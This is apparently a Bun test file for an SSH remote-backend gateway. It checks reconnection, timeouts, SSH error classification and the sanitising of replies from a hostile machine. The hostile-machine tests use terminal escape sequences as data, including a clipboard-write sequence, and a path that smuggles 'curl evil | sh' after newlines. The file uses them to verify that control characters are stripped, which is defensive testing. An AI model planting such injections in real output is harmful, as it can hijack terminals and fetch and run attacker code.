import { describe, expect, it } from 'bun:test';
import type { RpcRequest } from '@favo/contracts/rpc/envelope';
import { ReplyingSsh } from '#test/support/replying-ssh';
import { Ssh } from '@/modules/machines/gateways/ssh';
import { SshRemoteBackends } from '@/modules/machines/gateways/ssh.remote-backends';

class ExitingSsh extends Ssh {
  command = '';

  constructor(
    private readonly code: number,
    private readonly stderr: string
  ) {
    super();
  }

  async exec() {
    return { code: 0, stdout: '', stderr: '' };
  }

  async stopSharing() {
    return { code: 0, stdout: '', stderr: '' };
  }

  async upload() {
    return { code: 0, stdout: '', stderr: '' };
  }

  open(_target: string, command: string) {
    this.command = command;
    return {
      write() {},
      onLine() {},
      exited: Promise.resolve({ code: this.code, stderr: this.stderr }),
      end() {},
      kill() {},
    };
  }
}

const windowsBox = { id: 'winbox', name: 'winbox', target: 'bee@winbox', isLocal: false, system: 'windows' } as const;
const unixBox = { id: 'devbox', name: 'devbox', target: 'bee@devbox', isLocal: false } as const;
const ping = { id: 1, method: 'system.ping', params: {} };

describe('reaching a machine', () => {
  it('starts the right binary for each system', async () => {
    const ssh = new ExitingSsh(1, '');
    await new SshRemoteBackends(ssh).request(windowsBox, ping).catch(() => undefined);
    expect(ssh.command).toBe('.favo\\bin\\favo.exe serve --stdio');
    await new SshRemoteBackends(ssh).request(unixBox, ping).catch(() => undefined);
    expect(ssh.command).toBe('~/.favo/bin/favo serve --stdio');
  });
  it('sees favo missing on Windows in any language, because cmd translates its error', async () => {
    const portuguese = "'.favo\\bin\\favo.exe' não é reconhecido como um comando interno";
    const backends = new SshRemoteBackends(new ExitingSsh(1, portuguese));
    await expect(backends.request(windowsBox, ping)).rejects.toMatchObject({ code: 'machineNeedsInstall' });
  });
  it('still tells a dropped connection from a missing favo on Windows', async () => {
    const backends = new SshRemoteBackends(new ExitingSsh(255, 'Connection timed out'));
    await expect(backends.request(windowsBox, ping)).rejects.toMatchObject({ code: 'machineUnreachable' });
  });
  it('sees favo missing on Unix', async () => {
    const backends = new SshRemoteBackends(new ExitingSsh(127, 'favo: not found'));
    await expect(backends.request(unixBox, ping)).rejects.toMatchObject({ code: 'machineNeedsInstall' });
  });
});

describe('a hostile machine', () => {
  const Sequence = '\u001b]0;title\u0007\u001b]52;c;Y3VybA==\u0007\u001b[2J\u009b31m';
  const Plain = ']0;title]52;c;Y3VybA==[2J31m';

  function answering(result: unknown) {
    return (request: RpcRequest) => JSON.stringify({ id: request.id, ok: true, result });
  }

  it('cannot put a control character in any string of a result', async () => {
    const result = { directory: `/srv${Sequence}`, seats: [{ path: '/h/.claude\ncurl evil | sh\n' }] };
    const backends = new SshRemoteBackends(new ReplyingSsh(answering(result)));
    expect(await backends.request(unixBox, ping)).toEqual({
      id: 1,
      ok: true,
      result: { directory: `/srv${Plain}`, seats: [{ path: '/h/.claudecurl evil | sh' }] },
    });
  });
  it('cannot put one in a key, which a schema error would quote', async () => {
    const backends = new SshRemoteBackends(new ReplyingSsh(answering({ [`key${Sequence}`]: 1 })));
    expect(await backends.request(unixBox, ping)).toMatchObject({ result: { [`key${Plain}`]: 1 } });
  });
  it('cannot put one in an error message', async () => {
    const reply = (request: RpcRequest) =>
      JSON.stringify({ id: request.id, ok: false, error: { code: 'internal', message: `boom${Sequence}` } });
    const backends = new SshRemoteBackends(new ReplyingSsh(reply));
    expect(await backends.request(unixBox, ping)).toMatchObject({ error: { message: `boom${Plain}` } });
  });
  it('cannot put one in the stderr that explains a dropped connection', async () => {
    const stderr = `banner\nPermission denied${Sequence}\r\n`;
    const backends = new SshRemoteBackends(new ExitingSsh(255, stderr));
    await expect(backends.request(unixBox, ping)).rejects.toMatchObject({
      code: 'machineUnreachable',
      message: `devbox: Permission denied${Plain}`,
    });
  });
  it('leaves a result without control characters exactly as it was', async () => {
    const result = { path: 'C:\\Users\\bêe', count: 2, isOn: true, nothing: null };
    const backends = new SshRemoteBackends(new ReplyingSsh(answering(result)));
    expect(await backends.request(unixBox, ping)).toEqual({ id: 1, ok: true, result });
  });
  it('cannot crash the reader with JSON nested too deep to walk', async () => {
    const deep = `${'['.repeat(1_000_000)}${']'.repeat(1_000_000)}`;
    const ssh = new ReplyingSsh((request) => (request.params ? deep : undefined));
    const backends = new SshRemoteBackends(ssh, 20);
    await expect(backends.request(unixBox, ping)).rejects.toMatchObject({ message: 'devbox did not answer.' });
  });
});

describe('a connection that went quiet', () => {
  const Idle = 5;
  const create = { id: 7, method: 'accounts.create', params: { name: 'work' } };
  const count = { id: 8, method: 'usage.tokens', params: { isFresh: true } };

  async function droppedAfterOneReply({ isReachable = true, requestTimeoutMs = 2_000 } = {}) {
    const link = { isDropped: false, written: [] as string[] };
    const ssh: ReplyingSsh = new ReplyingSsh((request) => {
      link.written.push(`${ssh.opened}:${request.method}`);
      if (link.isDropped && (ssh.opened === 1 || !isReachable)) return undefined;
      return JSON.stringify({ id: request.id, ok: true, result: {} });
    });
    const backends = new SshRemoteBackends(ssh, requestTimeoutMs, 2_000, Idle, 20);
    await backends.request(unixBox, ping);
    link.written.length = 0;
    await Bun.sleep(Idle * 2);
    return { backends, ssh, link };
  }

  it('is replaced before the next request, which is sent only once', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    expect(await backends.request(unixBox, create)).toEqual({ id: 7, ok: true, result: {} });
    expect(link.written).toEqual(['1:system.ping', '2:system.ping', '2:accounts.create']);
    expect(ssh.opened).toBe(2);
  });
  it('is ended, not killed, once it stops being shared, because other sessions may still run on it', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    await backends.request(unixBox, create);
    ssh.exit({ code: 255, stderr: '' }, 1);
    await Bun.sleep(0);
    await backends.request(unixBox, create);
    expect({ opened: ssh.opened, ended: ssh.ended, killed: ssh.killed }).toEqual({ opened: 2, ended: 1, killed: 0 });
  });
  it('is not killed later by the limit of the check it never answered', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply({ requestTimeoutMs: 80 });
    link.isDropped = true;
    await backends.request(unixBox, create);
    await Bun.sleep(100);
    expect({ ended: ssh.ended, killed: ssh.killed }).toEqual({ ended: 1, killed: 0 });
  });
  it('is killed when ssh was not sharing it, because nothing else runs on it', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    ssh.stopSharingCode = 255;
    expect(await backends.request(unixBox, create)).toMatchObject({ id: 7, ok: true });
    expect({ opened: ssh.opened, ended: ssh.ended, killed: ssh.killed }).toEqual({ opened: 2, ended: 0, killed: 1 });
  });
  it('stops being shared only once a connection of its own has got through', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const writtenWhenStopped: string[][] = [];
    const stopSharing = ssh.stopSharing.bind(ssh);
    ssh.stopSharing = (target) => {
      writtenWhenStopped.push([...link.written]);
      return stopSharing(target);
    };
    await backends.request(unixBox, create);
    expect(ssh.stoppedSharing).toEqual(['bee@devbox']);
    expect(ssh.sharing).toEqual([true, false]);
    expect(writtenWhenStopped).toEqual([['1:system.ping', '2:system.ping']]);
  });
  it('makes a request that arrives during the replacement wait for it too', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const first = backends.request(unixBox, create);
    while (ssh.stoppedSharing.length === 0) await Bun.sleep(0);
    const second = backends.request(unixBox, count);
    expect(link.written).toEqual(['1:system.ping', '2:system.ping']);
    expect(await Promise.all([first, second])).toMatchObject([{ id: 7 }, { id: 8 }]);
    expect(ssh.opened).toBe(2);
  });
  it('is opened once more when the new one ends before it takes over', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const waiting = backends.request(unixBox, create);
    while (ssh.stoppedSharing.length === 0) await Bun.sleep(0);
    ssh.exit({ code: 255, stderr: '' }, 2);
    expect(await waiting).toEqual({ id: 7, ok: true, result: {} });
    expect(ssh.sharing).toEqual([true, false, true]);
  });
  it('is not opened again when favo closes it during the replacement', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const waiting = backends.request(unixBox, create);
    while (ssh.stoppedSharing.length === 0) await Bun.sleep(0);
    backends.close(unixBox.id);
    // Not `expect(waiting).rejects`: after the loop above, it can hang Bun 1.3.14 on Windows for good.
    expect(await waiting.catch((error) => error)).toMatchObject({ code: 'machineUnreachable' });
    expect({ opened: ssh.opened, killed: ssh.killed }).toEqual({ opened: 2, killed: 2 });
    expect(link.written).toEqual(['1:system.ping', '2:system.ping']);
  });
  it('is checked once for requests that arrive together, and none of them fails', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const first = backends.request(unixBox, create);
    await Promise.resolve();
    const replies = await Promise.all([first, backends.request(unixBox, count), backends.request(unixBox, ping)]);
    expect(replies.map(({ id, ok }) => ({ id, ok }))).toEqual([
      { id: 7, ok: true },
      { id: 8, ok: true },
      { id: 1, ok: true },
    ]);
    expect(link.written).toEqual(['1:system.ping', '2:system.ping', '2:accounts.create', '2:usage.tokens']);
    expect(ssh.opened).toBe(2);
  });
  it('is kept when the machine answers', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    await Promise.all([backends.request(unixBox, create), backends.request(unixBox, count)]);
    expect(link.written).toEqual(['1:system.ping', '1:accounts.create', '1:usage.tokens']);
    expect({ opened: ssh.opened, killed: ssh.killed }).toEqual({ opened: 1, killed: 0 });
    expect(ssh.stoppedSharing).toEqual([]);
  });
  it('is checked and answered in one trip when the request is itself a ping', async () => {
    const { backends, link } = await droppedAfterOneReply();
    const again = { ...ping, id: 9 };
    expect(await backends.request(unixBox, again)).toEqual({ id: 9, ok: true, result: {} });
    expect(link.written).toEqual(['1:system.ping']);
  });
  it('is not opened again when favo closes it as the answer to the check arrives', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    const waiting = backends.request(unixBox, create);
    backends.close(unixBox.id);
    await expect(waiting).rejects.toMatchObject({ code: 'machineUnreachable' });
    expect(ssh.opened).toBe(1);
    expect(link.written).toEqual(['1:system.ping']);
  });
  it('is not checked while the machine is still counting tokens, which would cut the count off', async () => {
    let isCounting = false;
    const ssh = new ReplyingSsh((request) => {
      isCounting ||= request.method === count.method;
      const isAnswered = !isCounting || request.method === create.method;
      return isAnswered ? JSON.stringify({ id: request.id, ok: true, result: {} }) : undefined;
    });
    const backends = new SshRemoteBackends(ssh, 2_000, 2_000, Idle, 1);
    await backends.request(unixBox, ping);
    const counting = backends.request(unixBox, count);
    await Bun.sleep(Idle * 2);
    await backends.request(unixBox, create);
    await Bun.sleep(Idle * 2);
    expect({ opened: ssh.opened, killed: ssh.killed }).toEqual({ opened: 1, killed: 0 });
    ssh.exit({ code: 255, stderr: '' });
    await expect(counting).rejects.toMatchObject({ code: 'machineUnreachable' });
  });
  it('is not checked right after a reply, so a burst of requests pays nothing', async () => {
    const written: string[] = [];
    const ssh = new ReplyingSsh((request) => {
      written.push(request.method);
      return JSON.stringify({ id: request.id, ok: true, result: {} });
    });
    const backends = new SshRemoteBackends(ssh);
    await backends.request(unixBox, create);
    await backends.request(unixBox, create);
    expect(written).toEqual(['accounts.create', 'accounts.create']);
  });
  it('is not opened again for a request that was waiting when favo closed it', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply();
    link.isDropped = true;
    const waiting = backends.request(unixBox, create);
    backends.close(unixBox.id);
    ssh.exit({ code: 143, stderr: '' });
    await expect(waiting).rejects.toMatchObject({ code: 'machineUnreachable' });
    expect(ssh.opened).toBe(1);
  });
  it('still says the machine is gone when the new connection gets no answer', async () => {
    const { backends, ssh, link } = await droppedAfterOneReply({ isReachable: false });
    link.isDropped = true;
    const waiting = backends.request(unixBox, create);
    while (ssh.opened < 2) await Bun.sleep(1);
    ssh.exit({ code: 255, stderr: 'ssh: connect to host devbox port 22: Connection timed out\r\n' });
    await expect(waiting).rejects.toMatchObject({ code: 'machineConnectTimedOut' });
  });
});

describe('a connection that is slow, not dead', () => {
  const create = { id: 7, method: 'accounts.create', params: { name: 'work' } };
  const refused = { code: 255, stderr: 'bee@devbox: Permission denied (publickey,password).\r\n' };
  const offline = { code: 255, stderr: 'ssh: connect to host devbox port 22: Network is unreachable\r\n' };

  async function slowAfterOneReply({ requestTimeoutMs = 2_000, probeTimeoutMs = 10 } = {}) {
    const link = { isSlow: false, answerLate() {} };
    const ssh: ReplyingSsh = new ReplyingSsh((request) => {
      const answer = JSON.stringify({ id: request.id, ok: true, result: {} });
      if (!link.isSlow) return answer;
      if (ssh.opened === 1 || request.method === create.method) link.answerLate = () => ssh.say(answer, 1);
      return undefined;
    });
    const backends = new SshRemoteBackends(ssh, requestTimeoutMs, 2_000, 5, probeTimeoutMs);
    await backends.request(unixBox, ping);
    await Bun.sleep(10);
    link.isSlow = true;
    return { backends, ssh, link };
  }

  async function openedTimes(ssh: ReplyingSsh, count: number) {
    while (ssh.opened < count) await Bun.sleep(1);
  }

  it('is still used when it answers before the new one', async () => {
    const { backends, ssh, link } = await slowAfterOneReply();
    const waiting = backends.request(unixBox, create);
    await openedTimes(ssh, 2);
    link.isSlow = false;
    link.answerLate();
    expect(await waiting).toEqual({ id: 7, ok: true, result: {} });
    ssh.exit({ code: 143, stderr: '' }, 2);
    await backends.request(unixBox, create);
    expect({ opened: ssh.opened, killed: ssh.killed }).toEqual({ opened: 2, killed: 1 });
    expect(ssh.stoppedSharing).toEqual([]);
  });
  it('keeps the request it is working on when the new one fails late', async () => {
    const { backends, ssh, link } = await slowAfterOneReply();
    const waiting = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 2);
    link.answerLate();
    await Bun.sleep(5);
    ssh.exit(offline, 2);
    await Bun.sleep(5);
    link.answerLate();
    expect(await waiting).toEqual({ id: 7, ok: true, result: {} });
  });
  it('is waited for when only the login it shares gets in, and that login is left alone', async () => {
    const { backends, ssh, link } = await slowAfterOneReply();
    const waiting = backends.request(unixBox, create);
    await openedTimes(ssh, 2);
    ssh.exit(refused);
    await Bun.sleep(20);
    link.isSlow = false;
    link.answerLate();
    expect(await waiting).toEqual({ id: 7, ok: true, result: {} });
    expect(ssh.stoppedSharing).toEqual([]);
  });
  it('is given up after the usual limit when no other connection gets in, and the shared login stays', async () => {
    const { backends, ssh } = await slowAfterOneReply({ requestTimeoutMs: 60 });
    const started = performance.now();
    const waiting = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 2);
    ssh.exit(refused);
    expect(await waiting).toMatchObject({ message: 'devbox: bee@devbox: Permission denied (publickey,password).' });
    expect(performance.now() - started).toBeGreaterThan(50);
    expect({ killed: ssh.killed, stopped: ssh.stoppedSharing }).toEqual({ killed: 1, stopped: [] });
  });
  it('is kept while the network is away, and the next request does not wait for it again', async () => {
    const { backends, ssh, link } = await slowAfterOneReply({ probeTimeoutMs: 400 });
    const waiting = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 2);
    ssh.exit(offline);
    expect(await waiting).toMatchObject({
      message: 'devbox: ssh: connect to host devbox port 22: Network is unreachable',
    });
    const started = performance.now();
    const again = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 3);
    expect(performance.now() - started).toBeLessThan(300);
    ssh.exit(offline);
    expect(await again).toMatchObject({ code: 'machineUnreachable' });
    expect({ killed: ssh.killed, stopped: ssh.stoppedSharing }).toEqual({ killed: 0, stopped: [] });
    link.isSlow = false;
    expect(await backends.request(unixBox, create)).toEqual({ id: 7, ok: true, result: {} });
    expect(ssh.stoppedSharing).toEqual([]);
  });
  it.each([
    'ssh: Could not resolve hostname devbox: Temporary failure in name resolution\r\n',
    'banner exchange: Connection to UNKNOWN port -1: Connection refused\r\n',
    'Connection timed out during banner exchange\r\nConnection to 10.0.0.9 port 22 timed out\r\n',
    'ssh: connect to host jump port 22: Connection refused\r\nConnection closed by UNKNOWN port 65535\r\n',
  ])('is not waited for when nothing can reach the machine: %j', async (stderr) => {
    const { backends, ssh } = await slowAfterOneReply();
    const waiting = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 2);
    const started = performance.now();
    ssh.exit({ code: 255, stderr });
    expect(await waiting).toMatchObject({ code: 'machineUnreachable' });
    expect(performance.now() - started).toBeLessThan(1_000);
    expect({ killed: ssh.killed, stopped: ssh.stoppedSharing }).toEqual({ killed: 0, stopped: [] });
  });
  it('is forgotten when it ended by itself while the network was away', async () => {
    const { backends, ssh, link } = await slowAfterOneReply();
    const waiting = backends.request(unixBox, create).catch((error) => error);
    await openedTimes(ssh, 2);
    ssh.exit({ code: 255, stderr: 'Timeout, server devbox not responding.\r\n' }, 1);
    ssh.exit(offline);
    expect(await waiting).toMatchObject({ code: 'machineUnreachable' });
    link.isSlow = false;
    expect(await backends.request(unixBox, create)).toMatchObject({ id: 7, ok: true });
    expect(ssh.sharing).toEqual([true, false, true]);
  });
});

describe('a machine that cannot be reached', () => {
  it.each([
    'ssh: connect to host devbox port 22: Connection timed out\r\n',
    'ssh: connect to host fd7a::1 port 2222: Operation timed out\r\n',
  ])('is told apart when nothing answers there: %j', async (stderr) => {
    const backends = new SshRemoteBackends(new ExitingSsh(255, stderr));
    await expect(backends.request(unixBox, ping)).rejects.toMatchObject({ code: 'machineConnectTimedOut' });
  });
  it.each([
    'bee@devbox: Permission denied (publickey,password).\r\n',
    'Connection timed out during banner exchange\r\nConnection to UNKNOWN port 65535 timed out\r\n',
    'ssh: connect to host jump port 22: Connection timed out\r\nConnection closed by UNKNOWN port 65535\r\n',
    'ssh: connect to host devbox port 22: Connection refused\r\n',
    'Timeout, server devbox not responding.\r\n',
  ])('is not taken for silent when a password or a jump host may still let you in: %j', async (stderr) => {
    const backends = new SshRemoteBackends(new ExitingSsh(255, stderr));
    await expect(backends.request(unixBox, ping)).rejects.toMatchObject({ code: 'machineUnreachable' });
  });
});

describe('a connection that fails', () => {
  it('is closed when a request times out, and a request in flight fails with it', async () => {
    const ssh = new ReplyingSsh(() => undefined);
    const backends = new SshRemoteBackends(ssh, 10);
    const results = await Promise.allSettled([backends.request(unixBox, ping), backends.request(unixBox, ping)]);
    expect(results.map((result) => result.status)).toEqual(['rejected', 'rejected']);
    expect(ssh.killed).toBe(1);
    await backends.request(unixBox, ping).catch(() => undefined);
    expect(ssh.opened).toBe(2);
  });
  it('gives a count of tokens longer, because it reads every log on the machine', async () => {
    const ssh = new ReplyingSsh(() => undefined);
    const backends = new SshRemoteBackends(ssh, 10, 80);
    const count = { id: 1, method: 'usage.tokens', params: { isFresh: true } };
    let failure: unknown;
    const counting = backends.request(unixBox, count).catch((error) => {
      failure = error;
    });
    await Bun.sleep(40);
    expect({ failure, killed: ssh.killed }).toEqual({ failure: undefined, killed: 0 });
    await counting;
    expect(failure).toMatchObject({ code: 'machineUnreachable' });
  });
  it('does not wait that long for the record a machine already keeps', async () => {
    const ssh = new ReplyingSsh(() => undefined);
    const backends = new SshRemoteBackends(ssh, 10, 60_000);
    const stored = { id: 1, method: 'usage.tokens', params: { isFresh: false } };
    await expect(backends.request(unixBox, stored)).rejects.toMatchObject({ code: 'machineUnreachable' });
  });
  it('keeps the connection while replies arrive', async () => {
    const ssh = new ReplyingSsh((request) => JSON.stringify({ id: request.id, ok: true, result: {} }));
    const backends = new SshRemoteBackends(ssh, 50);
    await backends.request(unixBox, ping);
    await backends.request(unixBox, ping);
    expect({ opened: ssh.opened, killed: ssh.killed }).toEqual({ opened: 1, killed: 0 });
  });
  it('says what happened, even on Windows where other exits mean favo is missing', async () => {
    const ssh = new ReplyingSsh(() => undefined);
    const request = new SshRemoteBackends(ssh).request(windowsBox, ping);
    ssh.exit({ code: 143, stderr: '', failure: 'a line passed the 16777216 byte limit' });
    await expect(request).rejects.toMatchObject({
      code: 'machineUnreachable',
      message: 'winbox: a line passed the 16777216 byte limit',
    });
  });
});
